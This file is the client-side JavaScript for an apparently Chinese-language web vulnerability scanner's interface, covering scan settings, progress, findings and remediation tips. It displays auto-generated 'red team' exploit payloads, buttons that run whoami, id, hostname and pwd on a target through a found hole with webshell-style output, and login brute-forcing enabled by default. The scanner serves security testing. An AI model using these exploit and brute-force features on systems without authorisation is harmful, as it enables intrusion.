// Web Vulnerability Scanner UI - Client Script

// Configuration
const API_BASE = window.location.origin;
const WS_BASE = window.location.protocol === 'https:' ? 'wss:' : 'ws:';

// State
let ws = null;
let isConnected = false;
let isScanning = false;
let currentScanId = null;
let pages = [];
let vulnerabilities = [];
let apiKeyConfigured = false;

// DOM Elements
const elements = {
  statusBadge: document.getElementById('statusBadge'),
  scanForm: document.getElementById('scanForm'),
  startBtn: document.getElementById('startBtn'),
  stopBtn: document.getElementById('stopBtn'),
  target: document.getElementById('target'),
  maxDepth: document.getElementById('maxDepth'),
  maxPages: document.getElementById('maxPages'),
  concurrency: document.getElementById('concurrency'),
  enableXSS: document.getElementById('enableXSS'),
  enableSQLi: document.getElementById('enableSQLi'),
  enablePathTraversal: document.getElementById('enablePathTraversal'),
  enableCSRF: document.getElementById('enableCSRF'),
  enableSSRF: document.getElementById('enableSSRF'),
  enableCVE: document.getElementById('enableCVE'),
  enableHeaders: document.getElementById('enableHeaders'),
  enablePorts: document.getElementById('enablePorts'),
  enableSensitive: document.getElementById('enableSensitive'),
  useVision: document.getElementById('useVision'),
  statPhase: document.getElementById('statPhase'),
  statPages: document.getElementById('statPages'),
  statVulns: document.getElementById('statVulns'),
  progressFill: document.getElementById('progressFill'),
  vulnList: document.getElementById('vulnList'),
  pageList: document.getElementById('pageList'),
  logList: document.getElementById('logList'),
  vulnCount: document.getElementById('vulnCount'),
  pageCount: document.getElementById('pageCount'),
  summaryModal: document.getElementById('summaryModal'),
  summaryContent: document.getElementById('summaryContent'),
  settingsModal: document.getElementById('settingsModal'),
  historyModal: document.getElementById('historyModal'),
  historyList: document.getElementById('historyList'),
  apiKeyWarning: document.getElementById('apiKeyWarning'),
  apiKey: document.getElementById('apiKey'),
  llmProvider: document.getElementById('llmProvider'),
  llmModel: document.getElementById('llmModel'),
  llmBaseUrl: document.getElementById('llmBaseUrl'),
  visionProvider: document.getElementById('visionProvider'),
  visionModel: document.getElementById('visionModel'),
  enableProxy: document.getElementById('enableProxy'),
  proxyUrl: document.getElementById('proxyUrl'),
  proxySettings: document.getElementById('proxySettings'),
  settingsBtn: document.getElementById('settingsBtn'),
  historyBtn: document.getElementById('historyBtn'),
  // Live View elements
  liveViewPanel: document.getElementById('liveViewPanel'),
  liveScreenshot: document.getElementById('liveScreenshot'),
  elementOverlay: document.getElementById('elementOverlay'),
  clickIndicator: document.getElementById('clickIndicator'),
  liveUrl: document.getElementById('liveUrl'),
  liveAction: document.getElementById('liveAction'),
  elementsItems: document.getElementById('elementsItems'),
  // Tech Stack elements
  techStackPanel: document.getElementById('techStackPanel'),
  techStackContent: document.getElementById('techStackContent'),
};

// 当前检测到的技术栈
let detectedTechStack = {};

// Initialize
function init() {
  connectWebSocket();
  setupEventListeners();
  loadConfig();
  checkApiKey();
  loadResumableScans();
  setupSettingsListeners();
}

// Setup settings listeners
function setupSettingsListeners() {
  // Proxy toggle
  if (elements.enableProxy) {
    elements.enableProxy.addEventListener('change', () => {
      elements.proxySettings.style.display = elements.enableProxy.checked ? 'block' : 'none';
    });
  }

  // Smart Crawler toggle
  const useSmartCrawler = document.getElementById('useSmartCrawler');
  const smartCrawlerOptions = document.getElementById('smartCrawlerOptions');
  if (useSmartCrawler && smartCrawlerOptions) {
    useSmartCrawler.addEventListener('change', () => {
      smartCrawlerOptions.style.display = useSmartCrawler.checked ? 'block' : 'none';
    });
  }

  // Login Bruteforce toggle
  const enableLoginBruteforce = document.getElementById('enableLoginBruteforce');
  const loginBruteforceOptions = document.getElementById('loginBruteforceOptions');
  if (enableLoginBruteforce && loginBruteforceOptions) {
    enableLoginBruteforce.addEventListener('change', () => {
      loginBruteforceOptions.style.display = enableLoginBruteforce.checked ? 'block' : 'none';
    });
  }
}

// Provider change handlers
function onProviderChange() {
  const provider = elements.llmProvider.value;
  const modelSelect = elements.llmModel;

  // Update model options based on provider
  modelSelect.innerHTML = '';

  if (provider === 'qwen') {
    modelSelect.innerHTML = `
      <option value="qwen-turbo">qwen-turbo (快速)</option>
      <option value="qwen-plus">qwen-plus (均衡)</option>
      <option value="qwen-max">qwen-max (强力)</option>
    `;
    elements.llmBaseUrl.placeholder = 'https://dashscope.aliyuncs.com/compatible-mode/v1';
  } else if (provider === 'openai') {
    modelSelect.innerHTML = `
      <option value="gpt-3.5-turbo">gpt-3.5-turbo</option>
      <option value="gpt-4">gpt-4</option>
      <option value="gpt-4-turbo">gpt-4-turbo</option>
    `;
    elements.llmBaseUrl.placeholder = 'https://api.openai.com/v1';
  } else if (provider === 'ollama') {
    modelSelect.innerHTML = `
      <option value="llama3">llama3</option>
      <option value="mistral">mistral</option>
      <option value="qwen2">qwen2</option>
      <option value="deepseek-coder">deepseek-coder</option>
    `;
    elements.llmBaseUrl.value = 'http://localhost:11434/v1';
    elements.llmBaseUrl.placeholder = 'http://localhost:11434/v1';
  } else {
    modelSelect.innerHTML = '<option value="custom">自定义模型</option>';
  }
}
window.onProviderChange = onProviderChange;

function onVisionProviderChange() {
  const provider = elements.visionProvider.value;
  const modelSelect = elements.visionModel;

  modelSelect.innerHTML = '';

  if (provider === 'qwen') {
    modelSelect.innerHTML = `
      <option value="qwen-vl-plus">qwen-vl-plus (推荐)</option>
      <option value="qwen-vl-max">qwen-vl-max (强力)</option>
    `;
  } else if (provider === 'openai') {
    modelSelect.innerHTML = `
      <option value="gpt-4-vision-preview">gpt-4-vision</option>
      <option value="gpt-4o">gpt-4o</option>
    `;
  } else if (provider === 'ollama') {
    modelSelect.innerHTML = `
      <option value="llava">llava (推荐)</option>
      <option value="bakllava">bakllava</option>
      <option value="minicpm-v">minicpm-v</option>
    `;
  } else {
    modelSelect.innerHTML = '<option value="disabled">已禁用</option>';
  }
}
window.onVisionProviderChange = onVisionProviderChange;

// Check API Key Status
async function checkApiKey() {
  try {
    const response = await fetch(`${API_BASE}/api/settings/apikey/check`);
    const data = await response.json();

    apiKeyConfigured = data.configured;

    if (!apiKeyConfigured) {
      elements.apiKeyWarning.style.display = 'flex';
      elements.startBtn.disabled = true;
    } else {
      elements.apiKeyWarning.style.display = 'none';
      elements.startBtn.disabled = false;

      // Update settings form - LLM settings
      if (data.provider && elements.llmProvider) {
        elements.llmProvider.value = data.provider;
        onProviderChange(); // Update model options
      }
      if (data.model && elements.llmModel) {
        elements.llmModel.value = data.model;
      }
      if (data.llm_base_url && elements.llmBaseUrl) {
        elements.llmBaseUrl.value = data.llm_base_url;
      }

      // Update vision settings
      if (data.vision_provider && elements.visionProvider) {
        elements.visionProvider.value = data.vision_provider;
        onVisionProviderChange(); // Update vision model options
      }
      if (data.vision_model && elements.visionModel) {
        elements.visionModel.value = data.vision_model;
      }

      // Update proxy settings
      if (elements.enableProxy) {
        elements.enableProxy.checked = data.enable_proxy || false;
        if (elements.proxySettings) {
          elements.proxySettings.style.display = data.enable_proxy ? 'block' : 'none';
        }
      }
      if (data.proxy_url && elements.proxyUrl) {
        elements.proxyUrl.value = data.proxy_url;
      }
    }
  } catch (error) {
    console.error('Failed to check API key:', error);
  }
}

// WebSocket Connection
function connectWebSocket() {
  ws = new WebSocket(`${WS_BASE}//${window.location.host}/ws`);

  ws.onopen = () => {
    isConnected = true;
    addLog('info', '已连接到服务器');
    updateStatus('ready', '就绪');
  };

  ws.onclose = () => {
    isConnected = false;
    addLog('error', '与服务器断开连接');
    updateStatus('error', '断开连接');
    // Reconnect after 3 seconds
    setTimeout(connectWebSocket, 3000);
  };

  ws.onerror = () => {
    addLog('error', 'WebSocket 连接错误');
  };

  ws.onmessage = (event) => {
    const data = JSON.parse(event.data);
    handleMessage(data);
  };
}

// Handle WebSocket Messages
function handleMessage(data) {
  switch (data.type) {
    case 'connected':
      if (data.active_scans && data.active_scans.length > 0) {
        isScanning = true;
        currentScanId = data.active_scans[0];
        updateScanUI(true);
      }
      break;

    case 'scan_started':
      isScanning = true;
      currentScanId = data.scan_id;
      pages = [];
      vulnerabilities = [];
      updateScanUI(true);
      updateStatus('running', '扫描中');
      addLog('success', `开始扫描: ${data.target}`);
      clearResults();
      break;

    case 'progress':
      updateProgress(data);
      break;

    case 'page_discovered':
      addLog('info', `发现页面: ${data.url}`);
      break;

    case 'page_crawled':
      addPage(data);
      addLog('success', `爬取完成: ${data.url} (链接: ${data.linksFound}, 表单: ${data.formsFound})`);
      break;

    case 'vulnerability_potential':
      addLog('warning', `潜在漏洞 [${data.vulnType.toUpperCase()}]: ${data.location}`);
      break;

    case 'vulnerability_found':
    case 'vulnerability_confirmed':
      addVulnerability(data);
      addLog('vuln', `发现漏洞 [${data.severity.toUpperCase()}] ${data.vulnType.toUpperCase()}: ${data.location}`);
      break;

    case 'error':
      addLog('error', `错误: ${data.message}`);
      break;

    case 'scan_complete':
      isScanning = false;
      currentScanId = null;
      updateScanUI(false);
      updateStatus('ready', '完成');
      addLog('success', `扫描完成!`);
      showSummary(data.report);
      // Hide live view
      if (elements.liveViewPanel) {
        elements.liveViewPanel.style.display = 'none';
      }
      break;

    case 'scan_stopped':
      isScanning = false;
      currentScanId = null;
      updateScanUI(false);
      updateStatus('ready', '已停止');
      addLog('warning', data.resumable ? '扫描已停止 - 可以继续' : '扫描已停止');
      // Refresh resumable scans list
      loadResumableScans();
      // Hide live view
      if (elements.liveViewPanel) {
        elements.liveViewPanel.style.display = 'none';
      }
      break;

    // Vision mode events
    case 'screenshot':
      updateLiveScreenshot(data);
      break;

    case 'elements_detected':
      updateDetectedElements(data);
      break;

    case 'click_start':
      showClickStart(data);
      break;

    case 'click_complete':
      showClickComplete(data);
      break;

    // 技术栈检测事件
    case 'tech_detected':
      updateTechStack(data.summary || data.tech);
      break;

    case 'tech_summary':
      updateTechStack(data.tech);
      break;

    case 'scan_resumed':
      isScanning = true;
      currentScanId = data.scan_id;
      updateScanUI(true);
      updateStatus('running', '扫描中');
      addLog('success', `继续扫描: ${data.target} (从 ${data.phase} 阶段)`);
      break;
  }
}

// Update Status Badge
function updateStatus(state, text) {
  elements.statusBadge.className = `status-badge ${state}`;
  elements.statusBadge.querySelector('.status-text').textContent = text;
}

// Update Scan UI State
function updateScanUI(scanning) {
  elements.startBtn.disabled = scanning;
  elements.stopBtn.disabled = !scanning;
  elements.target.disabled = scanning;
  elements.maxDepth.disabled = scanning;
  elements.maxPages.disabled = scanning;
  elements.concurrency.disabled = scanning;
}

// Update Progress
function updateProgress(data) {
  const phaseNames = {
    crawling: '🕷️ 爬取中',
    analyzing: '🔬 分析中',
    verifying: '✅ 验证中',
    reporting: '📝 生成报告',
    complete: '✨ 完成',
  };

  elements.statPhase.textContent = phaseNames[data.phase] || data.phase;
  elements.statPages.textContent = `${data.pagesCrawled}/${data.pagesDiscovered}`;
  elements.statVulns.textContent = data.vulnerabilitiesFound;

  // Update progress bar
  const progress = data.pagesDiscovered > 0
    ? (data.pagesCrawled / data.pagesDiscovered) * 100
    : 0;
  elements.progressFill.style.width = `${progress}%`;
}

// Add Page to List
function addPage(data) {
  pages.push(data);
  elements.pageCount.textContent = pages.length;

  const item = document.createElement('div');
  item.className = 'page-item';
  item.innerHTML = `
    <span class="page-url">${escapeHtml(data.url)}</span>
    <div class="page-stats">
      <span>🔗 ${data.linksFound}</span>
      <span>📝 ${data.formsFound}</span>
    </div>
  `;

  if (elements.pageList.querySelector('.empty-state')) {
    elements.pageList.innerHTML = '';
  }
  elements.pageList.appendChild(item);
}

// Add Vulnerability to List
function addVulnerability(data) {
  vulnerabilities.push(data);
  elements.vulnCount.textContent = vulnerabilities.length;

  const vulnIndex = vulnerabilities.length - 1;
  const item = document.createElement('div');
  item.className = `vuln-item ${data.severity}`;
  item.dataset.vulnIndex = vulnIndex; // Store the actual index
  item.onclick = () => showVulnDetail(vulnIndex);
  item.style.cursor = 'pointer';
  item.innerHTML = `
    <div class="vuln-header">
      <span class="vuln-type">${getVulnTypeName(data.vulnType)}</span>
      <span class="vuln-severity ${data.severity}">${getSeverityName(data.severity)}</span>
    </div>
    <div class="vuln-location">${escapeHtml(data.location)}</div>
    ${data.description ? `<div class="vuln-description">${escapeHtml(data.description)}</div>` : ''}
    <div class="vuln-hint">点击查看详情 →</div>
  `;

  if (elements.vulnList.querySelector('.empty-state')) {
    elements.vulnList.innerHTML = '';
  }
  elements.vulnList.insertBefore(item, elements.vulnList.firstChild);
}

// Show vulnerability detail modal
function showVulnDetail(index) {
  const vuln = vulnerabilities[index];
  if (!vuln) return;

  // 构建exploit信息（如果有）
  let exploitHtml = '';
  if (vuln.exploit || (vuln.exploitPayloads && vuln.exploitPayloads.length > 0)) {
    const exploitName = vuln.exploit || '自动生成的Exploit';
    const payloads = vuln.exploitPayloads || [];
    const verified = vuln.exploitVerified || false;

    exploitHtml = `
    <div class="vuln-detail-section exploit-section" style="background: linear-gradient(135deg, #f093fb 0%, #f5576c 100%); color: white; padding: 20px; border-radius: 8px; margin: 20px 0;">
      <h4 style="color: white;">🔥 红队Exploit</h4>
      <div style="margin: 10px 0;">
        <strong>Exploit名称:</strong> ${escapeHtml(exploitName)}
        ${verified ? '<span style="background: #10b981; padding: 2px 8px; border-radius: 4px; margin-left: 10px;">✅ 已验证</span>' : ''}
      </div>
      ${payloads.length > 0 ? `
      <div style="margin: 15px 0;">
        <strong>可用Payloads (${payloads.length}个):</strong>
        <div style="max-height: 300px; overflow-y: auto; margin-top: 10px;">
          ${payloads.slice(0, 10).map((p, i) => `
            <div style="background: rgba(0,0,0,0.2); padding: 10px; margin: 5px 0; border-radius: 4px; font-family: monospace; font-size: 12px; word-break: break-all;">
              <div style="color: #fbbf24; margin-bottom: 5px;">Payload ${i + 1}:</div>
              <code style="color: white;">${escapeHtml(p)}</code>
              <div style="margin-top: 8px; display: flex; gap: 8px;">
                <button class="btn btn-small" style="background: rgba(59, 130, 246, 0.3); flex: 1;" onclick="testPayload(${index}, ${i}, '${escapeHtml(p).replace(/'/g, "\\'")}')">🚀 测试</button>
                <button class="btn btn-small" style="background: rgba(255,255,255,0.2); flex: 1;" onclick="copyToClipboard('${escapeHtml(p).replace(/'/g, "\\'")}')">📋 复制</button>
              </div>
              <div id="payloadTestResult${index}_${i}" style="display: none; margin-top: 8px; padding: 8px; border-radius: 4px; background: rgba(0,0,0,0.3);"></div>
            </div>
          `).join('')}
          ${payloads.length > 10 ? `<div style="text-align: center; padding: 10px; opacity: 0.8;">... 还有 ${payloads.length - 10} 个payload</div>` : ''}
        </div>
      </div>
      ` : ''}
      <p style="font-size: 12px; opacity: 0.9; margin-top: 10px;">
        💡 这些payload由红队引擎自动生成，可用于漏洞验证和渗透测试。
      </p>
    </div>
    `;
  }

  // 构建测试按钮（如果有 location 且是高危或中危，或者是CVE类型）
  let testButtonHtml = '';
  const canTest = vuln.location && (
    vuln.severity === 'critical' ||
    vuln.severity === 'high' ||
    vuln.severity === 'medium' ||
    vuln.vulnType === 'cve' ||  // CVE类型也支持测试
    vuln.vulnType === 'sqli' ||  // SQL注入支持测试
    vuln.vulnType === 'xss'      // XSS支持测试
  );

  // 如果没有test_url，使用location作为测试URL
  const testUrl = vuln.test_url || vuln.location;

  // CVE类型的无害化验证按钮
  let cveVerifyHtml = '';
  if (vuln.vulnType === 'cve' && vuln.cve_id) {
    cveVerifyHtml = `
    <div class="vuln-detail-section" style="background: linear-gradient(135deg, #667eea 0%, #764ba2 100%); color: white; padding: 20px; border-radius: 8px; margin: 20px 0;">
      <h4 style="color: white;">🔬 CVE无害化验证</h4>
      <p>通过执行无害命令验证此CVE漏洞是否真实存在：</p>
      <div style="display: flex; gap: 10px; flex-wrap: wrap; margin: 15px 0;">
        <button class="cve-verify-btn" onclick="verifyCVE(${index}, 'whoami')">
          执行 whoami
        </button>
        <button class="cve-verify-btn" onclick="verifyCVE(${index}, 'pwd')">
          执行 pwd
        </button>
        <button class="cve-verify-btn" onclick="verifyCVE(${index}, 'hostname')">
          执行 hostname
        </button>
        <button class="cve-verify-btn" onclick="verifyCVE(${index}, 'id')">
          执行 id
        </button>
      </div>
      <div id="cveWebshell${index}" style="margin-top: 15px;"></div>
      <p style="font-size: 12px; opacity: 0.9; margin-top: 10px;">
        💡 这些命令是无害的，不会破坏目标系统。结果将以webshell风格显示。
      </p>
    </div>
    `;
  }

  if (canTest) {
    testButtonHtml = `
    <div class="vuln-detail-section test-section">
      <h4>🧪 漏洞测试</h4>
      <p>选择测试方式：</p>
      <div class="test-buttons">
        <button class="btn btn-warning test-payload-btn" onclick="testVulnerability(${index})">
          🚀 快速测试
        </button>
        <button class="btn btn-primary smart-verify-btn" onclick="smartVerifyVulnerability(${index})">
          🎯 智能验证
        </button>
        <a href="${escapeHtml(testUrl)}" target="_blank" class="btn btn-secondary">
          🔗 在新窗口打开
        </a>
      </div>
      
      <div class="ai-option">
        <label class="checkbox">
          <input type="checkbox" id="useAI${index}">
          <span>🤖 使用AI辅助（第3层验证）</span>
        </label>
        <small class="form-hint">
          ⚠️ 隐私保护：只发送URL结构信息，不发送完整URL
        </small>
      </div>
      
      <div class="test-url-box">
        <strong>测试URL:</strong>
        <code class="test-url">${escapeHtml(testUrl)}</code>
      </div>
      
      <!-- 快速测试结果 -->
      <div id="testResult${index}" class="test-result" style="display: none;">
        <div class="test-result-header">
          <strong>快速测试结果:</strong>
          <span class="test-status"></span>
        </div>
        <div class="test-result-content"></div>
      </div>
      
      <!-- 智能验证结果 -->
      <div id="smartTestResult${index}" class="test-result smart-result" style="display: none;">
        <div class="test-result-header">
          <strong>智能验证结果:</strong>
          <span class="test-status"></span>
        </div>
        <div class="test-result-content"></div>
      </div>
      
      <div class="test-comparison">
        <div class="comparison-item">
          <strong>🚀 快速测试:</strong> 发送单个payload，快速判断
        </div>
        <div class="comparison-item">
          <strong>🎯 智能验证:</strong> 三层验证（规则→自适应→AI），更准确
        </div>
      </div>
    </div>
    `;
  }

  const detailHtml = `
    <div class="vuln-detail-header ${vuln.severity}">
      <span class="vuln-detail-type">${getVulnTypeName(vuln.vulnType)}</span>
      <span class="vuln-detail-severity">${getSeverityName(vuln.severity)}</span>
      ${vuln.cve_id ? `<span class="vuln-cve-id">${vuln.cve_id}</span>` : ''}
    </div>
    <div class="vuln-detail-section">
      <h4>📍 位置</h4>
      <code>${escapeHtml(vuln.location)}</code>
    </div>
    ${vuln.description ? `
    <div class="vuln-detail-section">
      <h4>📝 描述</h4>
      <p>${escapeHtml(vuln.description)}</p>
    </div>
    ` : ''}
    ${vuln.payload ? `
    <div class="vuln-detail-section">
      <h4>💉 Payload / 建议</h4>
      <code class="payload">${escapeHtml(vuln.payload)}</code>
    </div>
    ` : ''}
    ${exploitHtml}
    ${cveVerifyHtml}
    ${testButtonHtml}
    <div class="vuln-detail-section">
      <h4>🛡️ 修复建议</h4>
      <p>${getRemediationAdvice(vuln.vulnType)}</p>
    </div>
  `;

  // Create or update detail modal
  let detailModal = document.getElementById('vulnDetailModal');
  if (!detailModal) {
    detailModal = document.createElement('div');
    detailModal.id = 'vulnDetailModal';
    detailModal.className = 'modal';
    detailModal.innerHTML = `
      <div class="modal-content modal-large">
        <div class="modal-header">
          <h2>🔍 漏洞详情</h2>
          <button class="btn-close" onclick="closeVulnDetail()">×</button>
        </div>
        <div class="vuln-detail-content" id="vulnDetailContent"></div>
        <div class="form-actions">
          <button class="btn btn-primary" onclick="closeVulnDetail()">关闭</button>
        </div>
      </div>
    `;
    document.body.appendChild(detailModal);
  }

  document.getElementById('vulnDetailContent').innerHTML = detailHtml;
  detailModal.classList.add('active');
}
window.showVulnDetail = showVulnDetail;

function closeVulnDetail() {
  const modal = document.getElementById('vulnDetailModal');
  if (modal) modal.classList.remove('active');
}
window.closeVulnDetail = closeVulnDetail;

// Test vulnerability function
async function testVulnerability(index) {
  const vuln = vulnerabilities[index];
  if (!vuln) return;

  // Use test_url if available, otherwise use location
  const testUrl = vuln.test_url || vuln.location;
  if (!testUrl) return;

  const resultDiv = document.getElementById(`testResult${index}`);
  const statusSpan = resultDiv.querySelector('.test-status');
  const contentDiv = resultDiv.querySelector('.test-result-content');

  // Show loading
  resultDiv.style.display = 'block';
  statusSpan.textContent = '⏳ 测试中...';
  statusSpan.className = 'test-status testing';
  contentDiv.innerHTML = '<div class="loading">正在发送测试请求...</div>';

  try {
    // Send test request through backend proxy
    const response = await fetch(`${API_BASE}/api/test/vulnerability`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({
        url: testUrl,
        vuln_type: vuln.vulnType,
        severity: vuln.severity,
        payload: vuln.payload,
        cve_id: vuln.cve_id || ''  // 传递CVE ID
      })
    });

    const result = await response.json();

    if (result.vulnerable) {
      // Vulnerability confirmed
      statusSpan.textContent = '✅ 漏洞确认';
      statusSpan.className = 'test-status vulnerable';

      let evidenceHtml = '<div class="test-evidence">';
      evidenceHtml += `<p><strong>状态码:</strong> ${result.status_code}</p>`;

      if (result.evidence) {
        evidenceHtml += `<p><strong>证据:</strong></p>`;
        evidenceHtml += `<pre class="evidence-code">${escapeHtml(result.evidence)}</pre>`;
      }

      if (result.response_snippet) {
        evidenceHtml += `<p><strong>响应片段:</strong></p>`;
        evidenceHtml += `<pre class="response-snippet">${escapeHtml(result.response_snippet)}</pre>`;
      }

      evidenceHtml += '</div>';
      contentDiv.innerHTML = evidenceHtml;

      addLog('vuln', `✅ 漏洞确认: ${vuln.vulnType} - ${vuln.location}`);
    } else {
      // Not vulnerable or uncertain
      statusSpan.textContent = result.uncertain ? '⚠️ 无法确认' : '❌ 未发现漏洞';
      statusSpan.className = result.uncertain ? 'test-status uncertain' : 'test-status safe';

      let messageHtml = '<div class="test-message">';
      messageHtml += `<p>${escapeHtml(result.message || '未检测到漏洞特征')}</p>`;

      if (result.status_code) {
        messageHtml += `<p><strong>状态码:</strong> ${result.status_code}</p>`;
      }

      if (result.response_snippet) {
        messageHtml += `<p><strong>响应片段:</strong></p>`;
        messageHtml += `<pre class="response-snippet">${escapeHtml(result.response_snippet)}</pre>`;
      }

      messageHtml += '</div>';
      contentDiv.innerHTML = messageHtml;

      addLog('info', `测试完成: ${vuln.vulnType} - ${result.message || '未发现漏洞'}`);
    }
  } catch (error) {
    statusSpan.textContent = '❌ 测试失败';
    statusSpan.className = 'test-status error';
    contentDiv.innerHTML = `<div class="test-error">测试失败: ${escapeHtml(error.message)}</div>`;
    addLog('error', `测试失败: ${error.message}`);
  }
}
window.testVulnerability = testVulnerability;

function getVulnTypeName(type) {
  const typeNames = {
    'xss': 'XSS 跨站脚本',
    'sqli': 'SQL 注入',
    'path_traversal': '路径遍历',
    'csrf': 'CSRF 跨站请求伪造',
    'ssrf': 'SSRF 服务端请求伪造',
    'cve': 'CVE 已知漏洞',
    'header': '安全头缺失',
    'auth_bypass': '认证绕过',
    'sensitive_data': '敏感数据泄露',
    'open_port': '危险端口开放',
    'rce': '远程代码执行',
    'lfi': '本地文件包含',
    'xxe': 'XXE 注入'
  };
  return typeNames[type] || type.toUpperCase();
}

function getSeverityName(severity) {
  const severityNames = {
    'critical': '严重',
    'high': '高危',
    'medium': '中危',
    'low': '低危',
    'info': '信息'
  };
  return severityNames[severity] || severity;
}

function getRemediationAdvice(vulnType) {
  const advice = {
    'xss': '对用户输入进行严格的输出编码，使用 Content-Security-Policy 头，避免使用 innerHTML。',
    'sqli': '使用参数化查询或预编译语句，避免拼接 SQL 字符串，对输入进行严格验证。',
    'path_traversal': '对文件路径进行规范化处理，使用白名单验证，避免直接使用用户输入构造文件路径。',
    'csrf': '使用 CSRF Token，验证 Referer 头，对敏感操作使用二次确认。',
    'ssrf': '限制服务端可访问的URL范围，使用白名单验证，禁止访问内网地址。',
    'cve': '及时更新受影响的组件到安全版本，关注官方安全公告。',
    'header': '配置适当的安全响应头：X-Frame-Options, X-XSS-Protection, Content-Security-Policy 等。',
    'auth_bypass': '加强认证机制，使用多因素认证，定期审计权限配置。',
    'sensitive_data': '对敏感数据进行加密存储和传输，实施最小权限原则，定期审计数据访问日志。',
    'open_port': '关闭不必要的端口，使用防火墙限制访问，定期进行端口扫描审计。',
    'rce': '严格验证用户输入，避免使用危险函数，使用沙箱环境执行不可信代码。',
    'lfi': '使用白名单验证文件路径，禁止用户控制文件包含路径。',
    'xxe': '禁用外部实体解析，使用安全的XML解析器配置。'
  };
  return advice[vulnType] || '请根据具体漏洞类型采取相应的安全措施。';
}

// Add Log Entry
function addLog(type, message) {
  const time = new Date().toLocaleTimeString();
  const entry = document.createElement('div');
  entry.className = `log-entry ${type}`;
  entry.innerHTML = `<span class="log-time">[${time}]</span>${escapeHtml(message)}`;

  elements.logList.appendChild(entry);
  elements.logList.scrollTop = elements.logList.scrollHeight;
}

// Clear Results
function clearResults() {
  pages = [];
  vulnerabilities = [];
  elements.vulnCount.textContent = '0';
  elements.pageCount.textContent = '0';
  elements.vulnList.innerHTML = '<div class="empty-state">暂无发现漏洞</div>';
  elements.pageList.innerHTML = '<div class="empty-state">暂无爬取页面</div>';
  elements.statPhase.textContent = '-';
  elements.statPages.textContent = '0/0';
  elements.statVulns.textContent = '0';
  elements.progressFill.style.width = '0%';
  // 清除技术栈
  clearTechStack();
}

// Show Summary Modal
function showSummary(report) {
  const severity = report.bySeverity || { critical: 0, high: 0, medium: 0, low: 0, info: 0 };
  const duration = report.duration ? Math.round(report.duration / 1000) : '-';

  elements.summaryContent.innerHTML = `
    <div class="summary-row">
      <span>目标</span>
      <span>${escapeHtml(report.target || '-')}</span>
    </div>
    <div class="summary-row">
      <span>扫描耗时</span>
      <span>${duration} 秒</span>
    </div>
    <div class="summary-row">
      <span>扫描页面</span>
      <span>${report.pagesScanned || 0} 个</span>
    </div>
    <div class="summary-row">
      <span>发现漏洞</span>
      <span>${report.totalVulnerabilities || 0} 个 (${report.confirmedVulnerabilities || 0} 个已确认)</span>
    </div>
    <div class="severity-counts">
      <div class="severity-count critical">
        <span class="count">${severity.critical || 0}</span>
        <span class="label">严重</span>
      </div>
      <div class="severity-count high">
        <span class="count">${severity.high || 0}</span>
        <span class="label">高危</span>
      </div>
      <div class="severity-count medium">
        <span class="count">${severity.medium || 0}</span>
        <span class="label">中危</span>
      </div>
      <div class="severity-count low">
        <span class="count">${severity.low || 0}</span>
        <span class="label">低危</span>
      </div>
      <div class="severity-count info">
        <span class="count">${severity.info || 0}</span>
        <span class="label">信息</span>
      </div>
    </div>
  `;
  elements.summaryModal.classList.add('active');
}

// Close Summary Modal
function closeSummary() {
  elements.summaryModal.classList.remove('active');
}
window.closeSummary = closeSummary;

// Setup Event Listeners
function setupEventListeners() {
  // Form Submit
  elements.scanForm.addEventListener('submit', async (e) => {
    e.preventDefault();

    if (!apiKeyConfigured) {
      openSettings();
      return;
    }

    const params = {
      target: elements.target.value,
      maxDepth: parseInt(elements.maxDepth.value),
      maxPages: parseInt(elements.maxPages.value),
      concurrency: parseInt(elements.concurrency.value),
      enableXSS: elements.enableXSS ? elements.enableXSS.checked : true,
      enableSQLi: elements.enableSQLi ? elements.enableSQLi.checked : true,
      enablePathTraversal: elements.enablePathTraversal ? elements.enablePathTraversal.checked : true,
      enableCSRF: elements.enableCSRF ? elements.enableCSRF.checked : true,
      enableSSRF: elements.enableSSRF ? elements.enableSSRF.checked : true,
      enableCVE: elements.enableCVE ? elements.enableCVE.checked : true,
      enableHeaders: elements.enableHeaders ? elements.enableHeaders.checked : true,
      enablePorts: elements.enablePorts ? elements.enablePorts.checked : false,
      enableSensitive: elements.enableSensitive ? elements.enableSensitive.checked : true,
      useVision: elements.useVision ? elements.useVision.checked : true,
      crawlSpeed: document.getElementById('crawlSpeed') ? document.getElementById('crawlSpeed').value : 'fast',
      maxActionsPerPage: 5,
      // 智能爬虫配置
      useSmartCrawler: document.getElementById('useSmartCrawler') ? document.getElementById('useSmartCrawler').checked : true,
      useAIEvaluation: document.getElementById('useAIEvaluation') ? document.getElementById('useAIEvaluation').checked : false,
      maxListPages: document.getElementById('maxListPages') ? parseInt(document.getElementById('maxListPages').value) : 5,
      maxDetailPages: document.getElementById('maxDetailPages') ? parseInt(document.getElementById('maxDetailPages').value) : 10,
      minValueScore: document.getElementById('minValueScore') ? parseFloat(document.getElementById('minValueScore').value) : 0.3,
      // 🔐 登录爆破配置
      enableLoginBruteforce: document.getElementById('enableLoginBruteforce') ? document.getElementById('enableLoginBruteforce').checked : true,
      bruteforceMaxAttempts: document.getElementById('bruteforceMaxAttempts') ? parseInt(document.getElementById('bruteforceMaxAttempts').value) : 30,
      bruteforceDelay: document.getElementById('bruteforceDelay') ? parseFloat(document.getElementById('bruteforceDelay').value) : 0.5,
    };

    // Show live view panel if vision mode is enabled
    if (params.useVision && elements.liveViewPanel) {
      elements.liveViewPanel.style.display = 'block';
      elements.liveAction.textContent = '正在启动浏览器...';
    }

    try {
      const response = await fetch(`${API_BASE}/api/scan/start`, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify(params),
      });

      const result = await response.json();
      if (!result.success) {
        addLog('error', `启动失败: ${result.detail || result.error}`);
      }
    } catch (error) {
      addLog('error', `请求失败: ${error.message}`);
    }
  });

  // Stop Button
  elements.stopBtn.addEventListener('click', async () => {
    if (!currentScanId) return;

    try {
      await fetch(`${API_BASE}/api/scan/${currentScanId}/stop`, { method: 'POST' });
    } catch (error) {
      addLog('error', `停止失败: ${error.message}`);
    }
  });

  // Tab Switching
  document.querySelectorAll('.tab').forEach(tab => {
    tab.addEventListener('click', () => {
      const tabName = tab.dataset.tab;

      document.querySelectorAll('.tab').forEach(t => t.classList.remove('active'));
      document.querySelectorAll('.tab-content').forEach(c => c.classList.remove('active'));

      tab.classList.add('active');
      document.getElementById(`${tabName}Tab`).classList.add('active');
    });
  });

  // Settings Button
  elements.settingsBtn.addEventListener('click', openSettings);

  // History Button
  elements.historyBtn.addEventListener('click', openHistory);
}

